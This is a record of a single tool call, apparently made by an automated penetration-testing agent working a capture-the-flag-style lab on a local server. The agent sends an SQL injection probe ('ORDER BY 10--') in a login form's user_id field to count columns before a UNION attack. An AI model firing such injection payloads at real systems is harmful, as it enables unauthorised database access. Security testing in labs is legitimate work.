# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用ORDER BY 10探测列数上界以确认注入点是否支持UNION回显

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若仍返回302/dashboard则继续增大N或改用UNION NULL测试","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32804/password/test\", \"method\": \"POST\", \"post-params\": \"username=test\u0026user_id=10032' ORDER BY 10--\u0026password=test\", \"redirect-times\": 0, \"show-request\": \"yes\", \"keyword\": \"flag\", \"regexp-match\": \"(flag\\\\{|error|SQL|syntax|Welcome|dashboard)\", \"timeout\": 10}","human_readable_thought":"用ORDER BY 10探测列数上界以确认注入点是否支持UNION回显","identifier":"sqli_order_by_10_probe","next_movements":[{"id":"sqli_union_column_enum","op":"doing"}]}
```

